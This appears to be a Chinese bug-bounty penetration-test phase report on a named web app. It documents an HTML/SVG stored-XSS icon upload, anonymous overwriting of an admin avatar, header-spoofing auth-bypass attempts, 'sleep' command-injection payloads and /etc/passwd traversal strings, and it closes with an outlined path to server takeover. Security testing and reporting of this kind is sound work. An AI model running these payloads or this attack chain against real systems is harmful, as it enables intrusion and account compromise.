# Phase 14（bbr）· 应用层 RCE 面深挖：meeting-app 图标任意扩展名上传 + 上传/管理鉴权与注入复核

- 日期：2026-12-17（UTC+8 22:03–22:15）
- 目标：`https://yjkftzczczc.yjkft.bbroot.com`
- 出口：Clash 代理 `http://127.0.0.1:7897`（出口 IP `168.144.131.3`），全程未用本机 IP
- 账号：`@xk5520`（低权 user），本轮登录 1 次成功（device 111，已踢，`/api/auth/me` → 401，RateLimit 19/20）
- 产物：`phase14/evidence/p14_meeting_app.json`、`p14_uploads_authz.json`、`p14_cmd_traversal.json`、`p14_icon_more.json`、`p14_cleanup.json`、`p14_avatar_restore.json`

---

## 1. 新发现

### BBR-24（中）`POST /api/meeting-app/config` 图标上传不限扩展名 → 同源托管 HTML/SVG（低权存储型 XSS）

- **前置**：任意登录用户都可 `POST /api/meeting/create` 创建自己的会议，再带 token 调用 `/api/meeting-app/config`。
- **请求**：`multipart/form-data`
  - `meetingId=6zwt5yr7kscb`（自建会议 id=4）
  - `appName=p14bxwxbvyw`（随机基准值）、`version=1.0`、`origin=https://yjkftzczczc.yjkft.bbroot.com`
  - `icon` 文件：文件名保留原始扩展名，服务端重命名为 `/uploads/app-icons/appicon-<毫秒时间戳>-<随机>.<原扩展名>`
- **实测（同一会议、逐个替换 icon）**：
  | 上传文件名 / 内容 | 落盘路径 | 匿名 GET 状态 | Content-Type | 结果 |
  |---|---|---|---|---|
  | `p14icon.png` 1×1 PNG | `/uploads/app-icons/appicon-1797516370826-83040.png` | 200 | `image/png` | 正常基准 |
  | `p14icon.html` `<html><script>document.title='p14'</script></html>` | `/uploads/app-icons/appicon-1797516591262-82879.html` | **200** | **`text/html; charset=UTF-8`** | **浏览器按 HTML 解析执行脚本（同源）** |
  | `p14i.svg` `<svg onload=...>` | `/uploads/app-icons/appicon-1797516628125-6840.svg` | 200 | `image/svg+xml` | 直接打开可执行脚本 |
  | `p14i.php` `<?php echo 1; ?>` | `/uploads/app-icons/appicon-1797516631566-15506.php` | 200 | `application/x-httpd-php` | 原样回显源码，未被 PHP 执行（Node/nginx 无 PHP-FPM） |
- **响应头**：`X-Content-Type-Options: nosniff` 存在，但 `text/html` 本身即活动文档，直接访问 URL 即执行；无需内联依赖。
- **影响**：低权用户（任意注册/被泄露的普通账号）可在主域 `yjkftzczczc.yjkft.bbroot.com` 上托管任意 HTML/SVG。若管理员在已登录状态下打开该链接，脚本可读取主站 `localStorage.token`（与 BBR-10 同源同存储），并调用管理接口；也可用于钓鱼/托管恶意页面，绕过平台“仅允许图片”的上传策略。**不构成服务器命令执行**。
- **修复**：icon 字段做 MIME+魔数白名单、只允许 png/jpg/webp 并服务端重编码为固定 `.png`；拒绝 svg/html/php 等；`/uploads` 全域加 `Content-Security-Policy: sandbox; default-src 'none'` 或独立无 Cookie 域；对 `/uploads/` 返回 `Content-Disposition: attachment`（图片除外）。
- **证据**：`p14_cmd_traversal.json`（appconfig_icon_html、appconfig_icon_fetch）、`p14_icon_more.json`（icon_svg、icon_php 及其 fetch）。

### BBR-04 扩展（中/低）`POST /api/zagent/avatar` 匿名上传分支已证实可替换管理员 kftzc 头像

- phase2 仅验证匿名空 body 清除（BBR-04）；本轮补测 multipart 上传分支：
  - 匿名 `POST /api/zagent/avatar`，multipart `file=@p14avypf.png`（70B PNG）→ HTTP 200 `{"code":0,"msg":"客服头像已更新","data":{"agentAccount":"kftzc","avatar":"/uploads/avatars/av-1797516485695-0b0c308337e745e385ff1344a5792267.png"}}`。
  - 说明该接口不校验 token，且把上传结果写到 **kftzc（role=admin）** 名下，是匿名可重复覆盖的管理员头像写入口。
- **处理**：按 phase2 相同方式匿名 `POST /api/zagent/avatar` 空 JSON body → `{"code":0,"msg":"已清除","data":{"agentAccount":"kftzc","avatar":""}}`，恢复到“头像为空”的基线。
- **证据**：`p14_uploads_authz.json`（zagent_avatar_anon）、`p14_avatar_restore.json`。

### BBR-08 复核（中）匿名图片上传（仅扩展名白名单、无内容校验）

- `POST /api/order/upload-image` 匿名 multipart PNG → 200 `上传成功`，落 `/uploads/1797516482530-dfaf8c33.png`；匿名 `.txt` → `图片上传失败: 仅支持 jpeg/jpg/png/gif/webp 格式图片`。
- `POST /api/chat/upload-image` 匿名 PNG → 200，落 `/uploads/1797516487268-70ab216b.png`。
- `POST /api/auth/avatar/upload` 带低权 token PNG → 200，落 `/uploads/avatars/av-1797516488844-dc7c35a0a08949d89c443dc587e7e486.png`（已用 `DELETE /api/auth/avatar` 移除，恢复空头像）。
- 文件匿名可读：`/uploads/...` 返回 200 `image/png` + `nosniff`（与 phase4 一致，无直接 XSS）。
- `POST /api/order/upload-image` 用文件名 `../../p14avypf.png` → 仍被重命名为 `1797516490598-3db25dd7.png`，无路径穿越。
- 证据：`p14_uploads_authz.json`。

---

## 2. 阴性 / 边界复核（应用层 RCE 方向）

### 2.1 管理上传/设置接口低权绕过：全部失败
带 `@xk5520` token 向 `/api/admin/upload` 发 multipart PNG，14 种变体全部 403（`无权限访问，仅管理员可操作`）：
- 路径：`/api/admin/upload/`、`/api/admin//upload`、`//api/admin/upload`（404 Express）、`/api/ADMIN/upload`、`/api/admin/%75pload`、`/api/admin/upload;.json`
- 头：`X-Forwarded-For: 127.0.0.1` + `X-Real-IP`；`X-Forwarded-User: kftzc` + `X-User-Role: admin`；`X-Original-URL`/`X-Rewrite-URL`；`X-HTTP-Method-Override` + `X-Admin: 1`
- 同类：`POST /api/settings`（403）、`POST /api/admin/test-oss`（403）、`GET /api/admin/monitoring/dashboard`（403）
- 说明鉴权按 JWT 角色判定，未受路径/代理头影响。

### 2.2 会议 APP 打包链路：环境未就绪，无可达命令执行
- `POST /api/meeting-app/config` 匿名 → 401；低权 token → 200 保存配置。
- `GET /api/meeting-app/status/6zwt5yr7kscb` → `status=not_started, apkExists=false`。
- `POST /api/meeting-app/generate`（低权 token，body `{"meetingId":"6zwt5yr7kscb"}`）→ 200 `{"code":1,"msg":"打包环境未就绪，配置已保存"}`，未进入构建，无 `buildLog`。
- `GET /api/meeting-app/download/6zwt5yr7kscb` → `code 1 安装包尚未生成，请先生成配置`。
- 结论：`appName/version/origin` 等字段当前不会进入打包脚本；未发现可触发的命令执行/模板注入点。

### 2.3 命令注入（时间盲测）
- `POST /api/caiji/xianyu`（低权 token）：
  - 基线 `https://example.com/`：707ms；
  - `https://example.com/?q=1;sleep${IFS}6;`：1742ms；`?q=$(sleep${IFS}6)`：1480ms；`?q=1|sleep${IFS}6`：1632ms。
  - 均未出现 ~6s 延迟；响应 `finalUrl` 中 `;` 与 `${IFS}` 被 URL 编码为 `$%7BIFS%7D`，说明走 Node `fetch/URL`，非 shell。
- `POST /api/order/upload-remote-image`：非图片后缀先被拒（`远程地址不是允许的图片类型`，~0.6s）；`https://example.com/a.png?q=1;sleep${IFS}6` → 384ms `下载远程图片失败: HTTP 404`，无执行迹象。
- 证据：`p14_cmd_traversal.json`、`p14_icon_more.json`。

### 2.4 路径穿越/任意文件读（仅安全系统文件）
- `GET /api/order/image/..%2f..%2f..%2fetc%2fpasswd`、`..%252f..%252f..%252fetc%252fpasswd`、`....//....//....//etc/passwd` → 全部 404 `图片不存在`。
- `GET /api/chat/image/..%2f..%2f..%2fetc%2fpasswd` → 404 `图片不存在`。
- `GET /api/meeting-app/download/....//....//etc/passwd` → 404 Express；`..%2f..%2f..%2fetc%2fpasswd` → 200 `code 1 尚未生成会议APP配置`（未读文件）。
- 证据：`p14_cmd_traversal.json`。

---

## 3. 副作用 / 清理

- **已恢复**：
  - kftzc 头像：上传测试 PNG 后，已用匿名空 body 清除，恢复为 phase2 后的空头像基线。
  - `@xk5520` 头像：上传测试 PNG 后，已 `DELETE /api/auth/avatar` → `avatar=""`。
  - 自建会议 id=4（`6zwt5yr7kscb`）：已 `POST /api/meeting/end` → `ended`，`meeting/my-active` 为空。
  - 设备 111：已 kick，`/api/auth/me` → 401。
- **残留文件（上传接口无删除能力，留待运营清理）**：
  - `/uploads/1797516482530-dfaf8c33.png`
  - `/uploads/1797516487268-70ab216b.png`
  - `/uploads/1797516490598-3db25dd7.png`
  - `/uploads/avatars/av-1797516485695-0b0c308337e745e385ff1344a5792267.png`（已解除引用）
  - `/uploads/avatars/av-1797516488844-dc7c35a0a08949d89c443dc587e7e486.png`（已解除引用）
  - `/uploads/app-icons/appicon-1797516370826-83040.png`
  - `/uploads/app-icons/appicon-1797516591262-82879.html`（**HTML 演示文件，建议优先删除**）
  - `/uploads/app-icons/appicon-1797516628125-6840.svg`（SVG 演示文件）
  - `/uploads/app-icons/appicon-1797516631566-15506.php`（PHP 源码文本，不执行）
- 会议 id=4 配置记录（`appName=p14ph7k2`，icon 指向上述 .php）；`meeting-app` 配置表留有 1 条低权测试记录。

## 4. 结论

应用层 RCE 方向本轮未找到可直接命令执行或写文件的链路：管理接口鉴权稳固、打包构建未启用、出网采集走安全 fetch、图片/文件路径做了穿越过滤。唯一新问题是会议 APP 图标上传的扩展名/MIME 缺失导致**低权用户可在主域托管并执行 HTML/SVG（存储型 XSS 交付面）**，需要管理员点击链接才能触发；另确认了 `/api/zagent/avatar` 匿名可覆盖管理员头像。

真正拿到服务器控制权的路径仍依赖：BBR-10（管理员会话 XSS）命中后获取管理员 token → 按 phase6 §7 验证 `admin/upload`、`settings`、`caiji` 等管理能力，再寻找主机侧提权。
